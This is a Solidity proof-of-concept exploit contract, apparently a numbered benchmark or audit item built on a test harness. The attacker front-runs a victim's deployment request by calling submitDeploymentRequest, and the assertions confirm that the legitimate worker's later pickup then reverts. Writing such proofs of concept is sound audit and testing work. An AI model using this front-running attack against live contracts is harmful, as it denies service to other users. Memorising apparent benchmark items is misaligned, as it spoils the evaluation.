// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_542_L00_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant WORKER = address(0xCAFE);
    address constant ATTACKER = address(0xA11CE);

    function _createReq(bytes32 pid) private returns (bytes32) {
        vm.prank(VICTIM);
        return blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);
        _victim(VICTIM);

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req1 = _createReq(pid1);
        bytes32 req2 = _createReq(pid2);

        bytes memory data1 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid1, req1
        );
        vm.prank(WORKER);
        bool okBefore = _probe("workerPickup", address(blueprint), data1);
        assertTrue(okBefore, "legit pickup before attack failed");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        bytes memory data2 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid2, req2
        );
        vm.prank(WORKER);
        bool okAfter = _probe("workerPickup", address(blueprint), data2);
        assertFalse(okAfter, "worker pickup after attack should revert");
    }
}
